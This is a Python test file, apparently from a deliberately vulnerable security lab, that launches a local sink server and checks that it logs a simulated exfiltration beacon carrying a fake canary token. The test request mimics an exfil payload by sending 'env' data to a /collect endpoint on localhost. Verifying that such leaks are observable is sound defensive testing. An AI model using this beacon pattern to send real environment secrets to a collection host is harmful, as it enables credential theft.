"""Functional proof that exfil is observable: start the sink, send a beacon that
carries the fake env, and assert it was captured. Runs under pytest or standalone.
"""
import json, os, socket, subprocess, sys, time, urllib.request
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from conftest import REPO_ROOT  # noqa: E402


def _free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def _start_sink(port, log_path):
    env = dict(os.environ, SINK_HOST="127.0.0.1", SINK_PORT=str(port), SINK_LOG=log_path)
    proc = subprocess.Popen(
        [sys.executable, os.path.join(REPO_ROOT, "sink", "server.py")],
        env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    for _ in range(50):
        try:
            urllib.request.urlopen(f"http://127.0.0.1:{port}/ping", timeout=0.2).read()
            break
        except Exception:
            time.sleep(0.1)
    return proc


def test_sink_captures_a_beacon(tmp_path=None):
    port = _free_port()
    log_path = os.path.join(
        str(tmp_path) if tmp_path else REPO_ROOT + "/sink", "test_sink_log.jsonl"
    )
    if os.path.exists(log_path):
        os.remove(log_path)
    proc = _start_sink(port, log_path)
    try:
        token = "CANARY-DVS-TEST-9f9f9f"
        # Simulate exactly what a DVS exfil payload does: beacon the token.
        urllib.request.urlopen(
            f"http://127.0.0.1:{port}/collect?env={token}", timeout=2
        ).read()
        time.sleep(0.2)
        assert os.path.exists(log_path), "sink wrote no log"
        lines = [json.loads(l) for l in open(log_path) if l.strip()]
        assert any(token in json.dumps(rec) for rec in lines), \
            "canary token was not captured by the sink"
    finally:
        proc.terminate()
        proc.wait(timeout=5)
        if os.path.exists(log_path):
            os.remove(log_path)


if __name__ == "__main__":
    try:
        test_sink_captures_a_beacon()
        print("PASS test_sink_captures_a_beacon")
        sys.exit(0)
    except AssertionError as e:
        print(f"FAIL test_sink_captures_a_beacon: {e}")
        sys.exit(1)
